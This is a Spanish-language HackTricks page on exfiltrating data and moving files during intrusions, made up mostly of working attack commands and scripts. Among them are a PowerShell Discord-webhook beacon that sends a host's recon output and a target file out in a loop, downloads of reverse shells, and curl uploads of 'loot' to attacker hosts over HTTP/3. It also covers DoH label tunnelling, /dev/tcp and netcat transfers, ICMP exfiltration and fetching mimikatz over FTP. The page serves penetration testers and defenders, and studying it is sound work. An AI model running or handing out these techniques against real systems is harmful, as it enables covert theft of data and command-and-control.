# <span class="translation-source-anchor" id="exfiltration"></span>Exfiltración

{{#include ../banners/hacktricks-training.md}}

> [!TIP]
> Para ver un ejemplo integral de cómo preparar el botín en `C:\Users\Public` y exfiltrarlo con Rclone para imitar copias de seguridad legítimas, revisa el siguiente flujo de trabajo.

{{#ref}}
../windows-hardening/windows-local-privilege-escalation/dll-hijacking/advanced-html-staged-dll-sideloading.md
{{#endref}}

## <span class="translation-source-anchor" id="commonly-whitelisted-domains-to-exfiltrate-information"></span>Dominios incluidos habitualmente en listas de permitidos para exfiltrar información

Consulta [https://lots-project.com/](https://lots-project.com/) para encontrar dominios incluidos habitualmente en listas de permitidos que se puedan aprovechar

## <span class="translation-source-anchor" id="copypaste-base64"></span>Copiar\&Pegar Base64

**Linux**

```bash
base64 -w0 <file> #Encode file
base64 -d file #Decode file
```

**Windows**

```
certutil -encode payload.dll payload.b64
certutil -decode payload.b64 payload.dll
```

## HTTP

**Linux**

```bash
wget 10.10.14.14:8000/tcp_pty_backconnect.py -O /dev/shm/.rev.py
wget 10.10.14.14:8000/tcp_pty_backconnect.py -P /dev/shm
curl 10.10.14.14:8000/shell.py -o /dev/shm/shell.py
fetch 10.10.14.14:8000/shell.py #FreeBSD
```

**Windows**

```bash
certutil -urlcache -split -f http://webserver/payload.b64 payload.b64
bitsadmin /transfer transfName /priority high http://example.com/examplefile.pdf C:\downloads\examplefile.pdf

#PS
(New-Object Net.WebClient).DownloadFile("http://10.10.14.2:80/taskkill.exe","C:\Windows\Temp\taskkill.exe")
Invoke-WebRequest "http://10.10.14.2:80/taskkill.exe" -OutFile "taskkill.exe"
wget "http://10.10.14.2/nc.bat.exe" -OutFile "C:\ProgramData\unifivideo\taskkill.exe"

Import-Module BitsTransfer
Start-BitsTransfer -Source $url -Destination $output
#OR
Start-BitsTransfer -Source $url -Destination $output -Asynchronous
```

### <span class="translation-source-anchor" id="upload-files"></span>Subir archivos

- [**SimpleHttpServerWithFileUploads**](https://gist.github.com/UniIsland/3346170)
- [**SimpleHttpServer que muestra GET y POST (también los encabezados)**](https://gist.github.com/carlospolop/209ad4ed0e06dd3ad099e2fd0ed73149)
- Módulo de Python [uploadserver](https://pypi.org/project/uploadserver/):

```bash
# Listen to files
python3 -m pip install --user uploadserver
python3 -m uploadserver
# With basic auth:
# python3 -m uploadserver --basic-auth hello:world

# Send a file
curl -X POST http://HOST/upload -H -F 'files=@file.txt'
# With basic auth:
# curl -X POST http://HOST/upload -H -F 'files=@file.txt' -u hello:world
```

### <span class="translation-source-anchor" id="https-server"></span>**Servidor HTTPS**

```python
# from https://gist.github.com/dergachev/7028596
# taken from http://www.piware.de/2011/01/creating-an-https-server-in-python/
# generate server.xml with the following command:
#    openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes
# run as follows:
#    python simple-https-server.py
# then in your browser, visit:
#    https://localhost:443

### PYTHON 2
import BaseHTTPServer, SimpleHTTPServer
import ssl

httpd = BaseHTTPServer.HTTPServer(('0.0.0.0', 443), SimpleHTTPServer.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket (httpd.socket, certfile='./server.pem', server_side=True)
httpd.serve_forever()
###

### PYTHON3
from http.server import HTTPServer, BaseHTTPRequestHandler
import ssl

httpd = HTTPServer(('0.0.0.0', 443), BaseHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, certfile="./server.pem", server_side=True)
httpd.serve_forever()
###

### USING FLASK
from flask import Flask, redirect, request
from urllib.parse import quote
app = Flask(__name__)
@app.route('/')
def root():
    print(request.get_json())
    return "OK"
if __name__ == "__main__":
    app.run(ssl_context='adhoc', debug=True, host="0.0.0.0", port=8443)
###
```

### HTTP/3 / QUIC

Si los controles de salida están configurados para inspeccionar el tráfico clásico **TCP/443** pero son permisivos con **UDP/443**, forzar **HTTP/3** puede trasladar la transferencia a **QUIC** en lugar de TLS sobre TCP. El endpoint del atacante necesita compatibilidad nativa con HTTP/3 (por ejemplo, un proxy inverso o un endpoint de carga que ya anuncie `Alt-Svc: h3`).

```bash
# Strict: fail if QUIC/H3 is not available
curl --http3-only -T loot.7z https://attacker-h3.example/upload

# Opportunistic: prefer H3, but fall back to h2/h1 if QUIC fails
curl --http3 -T loot.7z https://attacker-h3.example/upload

# Learn the server's Alt-Svc advertisement and reuse it
curl --alt-svc /tmp/altsvc.cache https://attacker-h3.example/
curl --alt-svc /tmp/altsvc.cache -T loot.7z https://attacker-h3.example/upload
```

Un artículo de investigación de 2025 (QUIC-Exfil) descubrió que los encabezados cifrados de QUIC y los cambios dinámicos de dirección pueden dificultar la detección de la exfiltración a nivel del cortafuegos más que los canales basados en TLS o DNS, y demostró un método basado en la dirección preferida por el servidor que disfraza la exfiltración como una migración de conexión del lado del servidor.<sup>[[9]](#references)</sup>

### <span class="translation-source-anchor" id="pre-signed--delegated-object-storage-uploads"></span>Cargas en almacenamiento de objetos con URL prefirmadas o delegadas

Cuando puedes generar u obtener una **URL firmada** de corta duración, la víctima solo necesita un cliente HTTPS normal. Esto evita instalar SDK de nube o credenciales de larga duración en el host.<sup>[[8]](#references)</sup> También puede mezclarse con el tráfico habitual de almacenamiento de objetos.

**Linux / macOS (AWS S3 `PUT` prefirmado)**

```bash
curl -X PUT -T loot.7z \
  -H 'Content-Type: application/octet-stream' \
  'https://bucket.s3.amazonaws.com/case123/loot.7z?<presigned-query>'
```

**Windows PowerShell (AWS S3 `PUT` prefirmado)**

```powershell
Invoke-WebRequest -Method Put -InFile .\loot.7z `
  -ContentType 'application/octet-stream' `
  -Uri $presignedUrl
```

**URL SAS de Azure Blob**

```bash
curl -X PUT --data-binary @loot.7z \
  -H 'x-ms-blob-type: BlockBlob' \
  -H 'Content-Type: application/octet-stream' \
  'https://acct.blob.core.windows.net/container/loot.7z?<sas>'
```

Notes:
- Las URL prefirmadas y los tokens SAS suelen limitar el **path**, el **método HTTP** y el **vencimiento**.<sup>[[8]](#references)[[10]](#references)</sup>
- Para `Put Blob` de Azure Blob, `x-ms-blob-type: BlockBlob` es obligatorio.<sup>[[10]](#references)</sup>
- Este patrón funciona bien con `curl`, `Invoke-WebRequest` o cualquier implante personalizado que pueda enviar una solicitud HTTPS `PUT` sin procesar.

### goshs

[goshs](https://github.com/patrickhener/goshs) es un reemplazo de un solo binario para `python3 -m http.server`.<sup>[[4]](#references)</sup>
Admite carga, descarga, WebDAV, SFTP, SMB, TLS, autenticación, enlaces compartidos y funciones de colaboración OOB (DNS, SMTP, captura de hashes NTLM).<sup>[[4]](#references)</sup>

```bash
# Serve current directory on port 8000
goshs

# Serve with HTTPS (self-signed)
goshs -s -ss

# Serve with basic auth
goshs -b user:password

# Upload-only mode
goshs -uo

# Read-only mode
goshs -ro

# Capture SMB NTLM hashes
goshs -smb -smb-domain CORP

# DNS callback server
goshs -dns -dns-ip 10.10.10.10

# SMTP callback server
goshs -smtp -smtp-domain [REDACTED]

# Tunnel via localhost.run (no port forwarding needed)
goshs -tunnel
```

## <span class="translation-source-anchor" id="webhooks-discordslackteams-for-c2--data-exfiltration"></span>Webhooks (Discord/Slack/Teams) para C2 y exfiltración de datos

Los webhooks son puntos de conexión HTTPS de solo escritura que aceptan JSON y partes de archivo opcionales. Suelen estar permitidos en dominios SaaS de confianza y no requieren claves OAuth/API, por lo que son útiles para enviar señales periódicas y exfiltrar datos con pocas trabas.<sup>[[5]](#references)[[6]](#references)</sup>

Conceptos clave:
- Punto de conexión: Discord usa https://discord.com/api/webhooks/<id>/<token>
- POST multipart/form-data con una parte llamada payload_json que contiene {"content":"..."} y partes de archivo opcionales llamadas file.
- Patrón de ciclo del operador: señal periódica -> reconocimiento de directorios -> exfiltración selectiva de archivos -> volcado de reconocimiento -> espera. HTTP 204 NoContent/200 OK confirma la entrega.

Prueba de concepto de PowerShell (Discord):

```powershell
# 1) Configure webhook and optional target file
$webhook = "https://discord.com/api/webhooks/YOUR_WEBHOOK_HERE"
$target  = Join-Path $env:USERPROFILE "Documents\SENSITIVE_FILE.bin"

# 2) Reuse a single HttpClient
$client = [System.Net.Http.HttpClient]::new()

function Send-DiscordText {
    param([string]$Text)
    $payload = @{ content = $Text } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($payload, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] text -> $($resp.StatusCode)"
}

function Send-DiscordFile {
    param([string]$Path, [string]$Name)
    if (-not (Test-Path $Path)) { return }
    $bytes = [System.IO.File]::ReadAllBytes($Path)
    $fileContent = New-Object System.Net.Http.ByteArrayContent(,$bytes)
    $fileContent.Headers.ContentType = [System.Net.Http.Headers.MediaTypeHeaderValue]::Parse("application/octet-stream")
    $json = @{ content = ":package: file exfil: $Name" } | ConvertTo-Json -Compress
    $jsonContent = New-Object System.Net.Http.StringContent($json, [System.Text.Encoding]::UTF8, "application/json")
    $mp = New-Object System.Net.Http.MultipartFormDataContent
    $mp.Add($jsonContent, "payload_json")
    $mp.Add($fileContent, "file", $Name)
    $resp = $client.PostAsync($webhook, $mp).Result
    Write-Host "[Discord] file $Name -> $($resp.StatusCode)"
}

# 3) Beacon/recon/exfil loop
$ctr = 0
while ($true) {
    $ctr++
    # Beacon
    $beacon = "━━━━━━━━━━━━━━━━━━`n:satellite: Beacon`n```User: $env:USERNAME`nHost: $env:COMPUTERNAME```"
    Send-DiscordText -Text $beacon

    # Every 2nd: quick folder listing
    if ($ctr % 2 -eq 0) {
        $dirs = @("Documents","Desktop","Downloads","Pictures")
        $acc = foreach ($d in $dirs) {
            $p = Join-Path $env:USERPROFILE $d
            $items = Get-ChildItem -Path $p -ErrorAction SilentlyContinue | Select-Object -First 3 -ExpandProperty Name
            if ($items) { "`n$d:`n - " + ($items -join "`n - ") }
        }
        Send-DiscordText -Text (":file_folder: **User Dirs**`n━━━━━━━━━━━━━━━━━━`n```" + ($acc -join "") + "```")
    }

    # Every 3rd: targeted exfil
    if ($ctr % 3 -eq 0) { Send-DiscordFile -Path $target -Name ([IO.Path]::GetFileName($target)) }

    # Every 4th: basic recon
    if ($ctr % 4 -eq 0) {
        $who = whoami
        $ip  = ipconfig | Out-String
        $tmp = Join-Path $env:TEMP "recon.txt"
        "whoami:: $who`r`nIPConfig::`r`n$ip" | Out-File -FilePath $tmp -Encoding utf8
        Send-DiscordFile -Path $tmp -Name "recon.txt"
    }

    Start-Sleep -Seconds 20
}
```

Notes:
- Se aplican patrones similares a otras plataformas de colaboración (Slack/Teams) mediante sus webhooks entrantes; ajuste la URL y el esquema JSON según corresponda.
- Para el análisis DFIR de artefactos de caché de Discord Desktop y la recuperación de webhooks/API, consulte la página relacionada a continuación.<sup>[[7]](#references)</sup>

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/discord-cache-forensics.md
{{#endref}}

## <span class="translation-source-anchor" id="telegram-bot-api-file-upload"></span>Carga de archivos mediante la API de bots de Telegram

Los archivos preparados pueden archivarse y enviarse por HTTPS a un chat de Telegram mediante el método `sendDocument` de la API de bots. El caso citado usó este canal para la exfiltración de archivos.<sup>[[16]](#references)[[17]](#references)</sup>

El remitente necesita un token de bot válido y un chat de destino donde el bot pueda publicar. Indica el chat como `chat_id` y el archivo local como campo `document` de multipart/form-data. La API alojada limita actualmente los documentos a 50 MB; comprueba el campo JSON `ok` para distinguir el éxito de un error de la API.<sup>[[18]](#references)</sup>

```bash
curl -sS -X POST "https://api.telegram.org/bot${BOT_TOKEN}/sendDocument" \
  -F "chat_id=${CHAT_ID}" \
  -F 'document=@./archive.zip'
```

## <span class="translation-source-anchor" id="registry-artifacts-as-a-return-channel"></span>Artefactos del registro como canal de retorno

Cuando el código ya se ejecuta en un trabajador de compilación o documentación y puede autenticarse en un registro de paquetes, el propio registro puede servir como canal de retorno. En los ejemplos de GemStuffer, una carga útil creó una **gema nueva** con archivos de respuesta obtenidos y trató de publicarla mediante `/api/v1/gems` de RubyGems; otra escribió la respuesta obtenida en `README.md`, eliminó su cargador `.yardopts`, y trató de publicar una **nueva versión de la misma gema**. Esto es distinto de un hook durante la instalación y requiere una credencial de publicación válida y acceso saliente al registro.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

Una segunda variante usó la **configuración de webhooks del registro como almacenamiento**, no como una llamada de retorno saliente. Comprimió una respuesta con zlib, la codificó en Base64 segura para URL, eliminó el relleno y la dividió en segmentos URL numerados de un máximo de 220 caracteres. Con una clave autorizada para administrar webhooks, `POST /api/v1/web_hooks` acepta `gem_name` y `url`; `GET /api/v1/web_hooks.json` muestra las URL guardadas para esa cuenta. Los segmentos numerados junto con un marcador de fin permiten que un lector autorizado reconstruya los datos. El host `example.com` del ejemplo era solo un marcador de posición dentro del valor guardado, no una prueba de que hubiera un endpoint C2 operativo ni de que la entrega se hubiera completado.<sup>[[13]](#references)[[14]](#references)</sup>

```text
POST /api/v1/web_hooks   gem_name=<owned-gem>&url=https://example.com/A000/<chunk>/
GET  /api/v1/web_hooks.json   # read stored URLs using the same account's key
```

Para la [ruta de ejecución inicial de YARD `.yardopts`](../pentesting-web/dependency-confusion.md#related-pattern-package-controlled-documentation-builds), el canal del registro es solo una posibilidad posterior a la ejecución. Debe observarse por separado que se haya realizado correctamente un `POST` o que exista después un artefacto legible; las muestras citadas muestran principalmente intentos de publicación y registro.<sup>[[12]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="windows-registry-values-for-staging-and-return"></span>Valores del Registro de Windows para el almacenamiento provisional y la devolución

Con ejecución de código en un host Windows y permiso para escribir una clave HKLM, el contenido de los archivos puede almacenarse provisionalmente en valores `REG_SZ` en vez de en archivos separados. En el flujo de trabajo descrito, PowerShell seleccionó hasta 40 archivos según su extensión y tamaño, los codificó en Base64 y almacenó la ruta original y el contenido codificado de cada uno en un valor numerado bajo `HKLM:\SOFTWARE`. También escribió un valor con el recuento. Esto es **almacenamiento provisional local**, no exfiltración mediante el propio registro; el informe describe copias SMB separadas y una carga HTTP.<sup>[[15]](#references)</sup>

El mismo informe describe un intento distinto de obtener credenciales de respaldo, que se ejecutó mediante DCOM/CIM y usó Remote Registry para devolver resultados desde `HKLM\SOFTWARE\VC31`. Se desconoce el resultado. El ejemplo abreviado siguiente ilustra el patrón de almacenamiento provisional de archivos financieros, no aquella ruta de devolución anterior.<sup>[[15]](#references)</sup>

```powershell
$files = Get-ChildItem '<share>' -Recurse -File | Where-Object {
    $_.Length -gt 0 -and $_.Length -lt 700KB -and
    $_.Extension -match '\.(txt|csv|xls|xlsx|pdf|docx)$'
} | Select-Object -First 40
$n = 0
foreach ($f in $files) {
    $n++
    $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($f.FullName))
    if ($b64.Length -lt 900000) {
        New-ItemProperty -Path HKLM:\SOFTWARE -Name ('FIN{0:D3}' -f $n) -Value ($f.FullName + '|' + $b64) -PropertyType String -Force | Out-Null
    }
}
New-ItemProperty -Path HKLM:\SOFTWARE -Name FINCOUNT -Value $n -PropertyType String -Force | Out-Null
```

Los nombres de los valores son arbitrarios. En este patrón, el contador se incrementa **antes** de comprobar el tamaño codificado. El script descrito también suprimía los errores de escritura. Por tanto, `FINCOUNT` registra los archivos considerados, no necesariamente los valores escritos; comprueba cuáles de ellos existen realmente.<sup>[[15]](#references)</sup> Para una ruta de devolución diferente, consulta [la recuperación de la salida de WMI con Impacket](../windows-hardening/lateral-movement/wmiexec.md#impacket-wmi-output-retrieval).

## <span class="translation-source-anchor" id="rclone-cloudobject-storage-exfiltration"></span>Rclone (exfiltración a almacenamiento en la nube o de objetos)

Los operadores actuales suelen **almacenar provisionalmente el botín de forma local** y luego usar [Rclone](https://rclone.org/) para que la transferencia parezca una tarea normal de copia de seguridad o sincronización. Un patrón práctico es:

1. Un destino remoto normal (`s3`, `webdav`, `drive`, `mega`, ...)
2. Un envoltorio `crypt` para que **el contenido y los nombres de archivo se cifren en el cliente**
3. Un envoltorio `chunker` opcional si el proveedor impone límites al tamaño de los objetos o si quieres usar unidades de carga más pequeñas

```bash
# 1) Create the storage backend remote (interactive)
rclone config              # ex: remote

# 2) Wrap it with client-side encryption
rclone config              # ex: secret -> remote:path

# 3) Optional: create a chunker overlay for large objects
rclone config              # ex: overlay -> secret:

# 4) Upload staged data
rclone copy /loot secret:$(hostname)-$(date +%F) \
  --transfers 2 --checkers 2 --bwlimit 4M
# If you created the chunker wrapper, upload to overlay:... instead
```

Notes:
- `crypt` puede cifrar tanto el contenido de los archivos como sus nombres.<sup>[[3]](#references)</sup>
- `chunker` divide de forma transparente los archivos grandes y los vuelve a ensamblar al descargarlos.<sup>[[11]](#references)</sup>
- `rclone.conf` guarda los secretos de `crypt` de forma **ofuscada** , lo que no constituye una protección sólida en reposo.<sup>[[3]](#references)</sup> Para operaciones de corta duración, es preferible usar un archivo de configuración temporal dedicado y eliminarlo después. Si tienes que conservarlo durante más tiempo, es preferible gestionar la configuración de forma cifrada (`RCLONE_CONFIG_PASS` / `--password-command`) en vez de dejar un archivo `rclone.conf` sin protección en el disco.<sup>[[11]](#references)</sup>
- Si el objetivo ya sincroniza con **OneDrive**, **Google Drive** o **Dropbox**, copiar el botín en el directorio sincronizado puede aprovechar un cliente ya aprobado, en lugar de instalar un nuevo binario de transferencia.

{{#ref}}
../generic-methodologies-and-resources/basic-forensic-methodology/specific-software-file-type-tricks/local-cloud-storage.md
{{#endref}}

## FTP

### <span class="translation-source-anchor" id="ftp-server-python"></span>Servidor FTP (Python)

```bash
pip3 install pyftpdlib
python3 -m pyftpdlib -p 21
```

### <span class="translation-source-anchor" id="ftp-server-nodejs"></span>Servidor FTP (NodeJS)

```
sudo npm install -g ftp-srv --save
ftp-srv ftp://0.0.0.0:9876 --root /tmp
```

### <span class="translation-source-anchor" id="ftp-server-pure-ftp"></span>Servidor FTP (pure-ftp)

```bash
apt-get update && apt-get install pure-ftp
```

```bash
#Run the following script to configure the FTP server
#!/bin/bash
groupadd ftpgroup
useradd -g ftpgroup -d /dev/null -s /etc ftpuser
pure-pwd useradd fusr -u ftpuser -d /ftphome
pure-pw mkdb
cd /etc/pure-ftpd/auth/
ln -s ../conf/PureDB 60pdb
mkdir -p /ftphome
chown -R ftpuser:ftpgroup /ftphome/
/etc/init.d/pure-ftpd restart
```

### <span class="translation-source-anchor" id="windows-client"></span>Cliente **Windows**

```bash
#Work well with python. With pure-ftp use fusr:ftp
echo open 10.11.0.41 21 > ftp.txt
echo USER anonymous >> ftp.txt
echo anonymous >> ftp.txt
echo bin >> ftp.txt
echo GET mimikatz.exe >> ftp.txt
echo bye >> ftp.txt
ftp -n -v -s:ftp.txt
```

## SMB

Kali como servidor

```bash
kali_op1> impacket-smbserver -smb2support kali `pwd` # Share current directory
kali_op2> smbserver.py -smb2support name /path/folder # Share a folder
#For new Win10 versions
impacket-smbserver -smb2support -user test -password test test `pwd`
```

O crea un recurso compartido SMB **con Samba**:

```bash
apt-get install samba
mkdir /tmp/smb
chmod 777 /tmp/smb
#Add to the end of /etc/samba/smb.conf this:
[public]
    comment = Samba on Ubuntu
    path = /tmp/smb
    read only = no
    browsable = yes
    guest ok = Yes
#Start samba
service smbd restart
```

Windows

```bash
CMD-Wind> \\10.10.14.14\path\to\exe
CMD-Wind> net use z: \\10.10.14.14\test /user:test test #For SMB using credentials

WindPS-1> New-PSDrive -Name "new_disk" -PSProvider "FileSystem" -Root "\\10.10.14.9\kali"
WindPS-2> cd new_disk:
```

### goshs
[goshs](https://github.com/patrickhener/goshs) es una alternativa de un solo binario que sirve archivos mediante SMB y captura hashes NTLM de los clientes que se conectan.<sup>[[4]](#references)</sup>

```bash
# Start SMB server with NTLM hash capture
goshs -smb -smb-domain CORP

# Also works for plain HTTP file serving
goshs
```

## SCP

El atacante debe tener SSHd en ejecución.

```bash
scp <username>@<Attacker_IP>:<directory>/<filename>
```

## SSHFS

Si la víctima tiene SSH, el atacante puede montar en su equipo un directorio de la víctima.

```bash
sudo apt-get install sshfs
sudo mkdir /mnt/sshfs
sudo sshfs -o allow_other,default_permissions <Target username>@<Target IP address>:<Full path to folder>/ /mnt/sshfs/
```

## NC

```bash
nc -lvnp 4444 > new_file
nc -vn <IP> 4444 < exfil_file
```

## /dev/tcp

### <span class="translation-source-anchor" id="download-file-from-victim"></span>Descargar un archivo de la víctima

```bash
nc -lvnp 80 > file #Inside attacker
cat /path/file > /dev/tcp/10.10.10.10/80 #Inside victim
```

### <span class="translation-source-anchor" id="upload-file-to-victim"></span>Cargar un archivo en la víctima

```bash
nc -w5 -lvnp 80 < file_to_send.txt # Inside attacker
# Inside victim
exec 6< /dev/tcp/10.10.10.10/4444
cat <&6 > file.txt
```

gracias a **@BinaryShadow\_**

## **ICMP**

```bash
# To exfiltrate the content of a file via pings you can do:
xxd -p -c 4 /path/file/exfil | while read line; do ping -c 1 -p $line <IP attacker>; done
#This will 4bytes per ping packet (you could probably increase this until 16)
```

```python
from scapy.all import *
#This is ippsec receiver created in the HTB machine Mischief
def process_packet(pkt):
    if pkt.haslayer(ICMP):
        if pkt[ICMP].type == 0:
            data = pkt[ICMP].load[-4:] #Read the 4bytes interesting
            print(f"{data.decode('utf-8')}", flush=True, end="")

sniff(iface="tun0", prn=process_packet)
```

## <span class="translation-source-anchor" id="dns-over-https-doh"></span>DNS sobre HTTPS (DoH)

Si el DNS clásico UDP/53 genera mucho ruido o está bloqueado, pero se permite ampliamente el HTTPS saliente, el patrón habitual de exfiltración mediante etiquetas DNS se puede encapsular en solicitudes **DoH** a un solucionador público. Mantén cada etiqueta muy por debajo del límite de 63 bytes y usa un alfabeto seguro para DNS, como Base32.

```bash
# Encode -> split into DNS-safe labels -> send via DoH
base32 -w0 /tmp/loot.bin | tr -d '=' | tr 'A-Z' 'a-z' | fold -w32 | \
  nl -nrz -w4 -s. | while read chunk; do
    curl --http2 -s \
      -H 'accept: application/dns-json' \
      "https://dns.google/resolve?name=${chunk}.exf.attacker.tld&type=TXT" \
      >/dev/null
  done
```

En el servidor DNS autoritativo de `exf.attacker.tld`, ordena las consultas por el prefijo numérico y reconstruye el flujo Base32. Así, el transporte se mantiene dentro de HTTPS hacia el solucionador, en lugar de usar DNS clásico UDP/53.<sup>[[2]](#references)</sup>

Para herramientas de túneles DNS bidireccionales completas (`iodine`, `dnscat2`, etc.), consulta [la página sobre túneles](tunneling-and-port-forwarding.md).

## **SMTP**

Si puedes enviar datos a un servidor SMTP, puedes crear uno para recibirlos con Python:

```bash
sudo python -m smtpd -n -c DebuggingServer :25
```

### goshs

[goshs](https://github.com/patrickhener/goshs) puede iniciar rápidamente un servidor SMTP para capturar respuestas de correo electrónico durante escenarios de exfiltración OOB.<sup>[[4]](#references)</sup>

```bash
# Start SMTP callback server
goshs -smtp -smtp-domain [REDACTED]
```

Los correos electrónicos recibidos y las respuestas se muestran directamente en la salida del terminal.
Se puede combinar con el servidor de respuesta DNS para ofrecer cobertura OOB completa:

```bash
# DNS + SMTP combined
goshs -dns -dns-ip 10.10.10.10 -smtp -smtp-domain [REDACTED]
```

## TFTP

De forma predeterminada en XP y 2003 (en otros sistemas, debe añadirse explícitamente durante la instalación)

En Kali, **inicia el servidor TFTP**:

```bash
#I didn't get this options working and I prefer the python option
mkdir /tftp
atftpd --daemon --port 69 /tftp
cp /path/tp/nc.exe /tftp
```

**Servidor TFTP en Python:**

```bash
pip install ptftpd
ptftpd -p 69 tap0 . # ptftp -p <PORT> <IFACE> <FOLDER>
```

En la **víctima**, conéctate al servidor Kali:

```bash
tftp -i <KALI-IP> get nc.exe
```

## PHP

Descarga un archivo con una instrucción PHP de una línea:

```bash
echo "<?php file_put_contents('nameOfFile', fopen('http://192.168.1.102/file', 'r')); ?>" > down2.php
```

## VBScript

```bash
Attacker> python -m SimpleHTTPServer 80
```

**Víctima**

```bash
echo strUrl = WScript.Arguments.Item(0) > wget.vbs
echo StrFile = WScript.Arguments.Item(1) >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DEFAULT = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PRECONFIG = 0 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_DIRECT = 1 >> wget.vbs
echo Const HTTPREQUEST_PROXYSETTING_PROXY = 2 >> wget.vbs
echo Dim http, varByteArray, strData, strBuffer, lngCounter, fs, ts >> wget.vbs
echo Err.Clear >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set http = CreateObject("WinHttp.WinHttpRequest.5.1") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("WinHttp.WinHttpRequest") >> wget.vbs
echo If http Is Nothing Then Set http =CreateObject("MSXML2.ServerXMLHTTP") >> wget.vbs
echo If http Is Nothing Then Set http = CreateObject("Microsoft.XMLHTTP") >> wget.vbs
echo http.Open "GET", strURL, False >> wget.vbs
echo http.Send >> wget.vbs
echo varByteArray = http.ResponseBody >> wget.vbs
echo Set http = Nothing >> wget.vbs
echo Set fs = CreateObject("Scripting.FileSystemObject") >> wget.vbs
echo Set ts = fs.CreateTextFile(StrFile, True) >> wget.vbs
echo strData = "" >> wget.vbs
echo strBuffer = "" >> wget.vbs
echo For lngCounter = 0 to UBound(varByteArray) >> wget.vbs
echo ts.Write Chr(255 And Ascb(Midb(varByteArray,lngCounter + 1, 1))) >> wget.vbs
echo Next >> wget.vbs
echo ts.Close >> wget.vbs
```

```bash
cscript wget.vbs http://10.11.0.5/evil.exe evil.exe
```

## Debug.exe

El programa `debug.exe` no solo permite inspeccionar archivos binarios, sino que también tiene la **capacidad de reconstruirlos a partir de código hexadecimal**. Esto significa que, al proporcionar el código hexadecimal de un archivo binario, `debug.exe` puede generar el archivo binario. Sin embargo, es importante tener en cuenta que debug.exe tiene una **limitación: solo puede ensamblar archivos de hasta 64 kb**.<sup>[[1]](#references)</sup>

```bash
# Reduce the size
upx -9 nc.exe
wine exe2bat.exe nc.exe nc.txt
```

A continuación, copia y pega el texto en el shell de Windows y se creará un archivo llamado nc.exe.

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Transferencia de archivos a Windows](https://chryzsh.gitbooks.io/pentestbook/content/transfering_files_to_windows.html)
- [2] [Google Public DNS: DNS sobre HTTPS (DoH)](https://developers.google.com/speed/public-dns/docs/doh)
- [3] [Backend `crypt` de Rclone](https://rclone.org/crypt/)
- [4] [goshs](https://github.com/patrickhener/goshs)
- [5] [Discord como C2 y las pruebas en caché que quedan atrás](https://www.pentestpartners.com/security-blog/discord-as-a-c2-and-the-cached-evidence-left-behind/)
- [6] [Webhooks de Discord: ejecutar un webhook](https://discord.com/developers/docs/resources/webhook#execute-webhook)
- [7] [Suite forense de Discord (analizador de caché)](https://github.com/jwdfir/discord_cache_parser)
- [8] [Subir objetos con URL prefirmadas - Amazon S3](https://docs.aws.amazon.com/AmazonS3/latest/userguide/PresignedUrlUploadObject.html)
- [9] [QUIC-Exfil: explotación de la función de dirección preferida del servidor de QUIC para realizar ataques de exfiltración de datos](https://arxiv.org/abs/2505.05292)
- [10] [Put Blob (API REST) - Azure Storage](https://learn.microsoft.com/en-us/rest/api/storageservices/put-blob)
- [11] [Documentación de Rclone](https://rclone.org/docs/#configuration-encryption)
- [12] [RubyHack: investigación de RubyGems y RubyDoc](https://www.rubyhack.ai/)
- [13] [Investigación de seguridad de JFrog: análisis de GemStuffer](https://research.jfrog.com/post/gemstuffer-openai-rubygems)
- [14] [API de RubyGems.org: métodos para gemas y webhooks](https://guides.rubygems.org/rubygems-org-api/)
- [15] [Bitdefender: 3AM ataca escuelas europeas](https://www.bitdefender.com/en-us/blog/businessinsights/3am-ransomware-hybrid-ai-attack)
- [16] [Virus Bulletin - Gorbag: orcos en la frontera (informe técnico)](https://virusbulletin.com/uploads/pdf/conference/vb2026/papers/Gorbag-Orcs-at-the-border.pdf)
- [17] [Investigación de ESET - Gorbag: orcos en la frontera recopilan información de inteligencia de Ucrania](https://welivesecurity.com/en/eset-research/gorbag-orcs-border-harvesting-intelligence-ukraine)
- [18] [API de bots de Telegram - sendDocument](https://core.telegram.org/bots/api#senddocument)
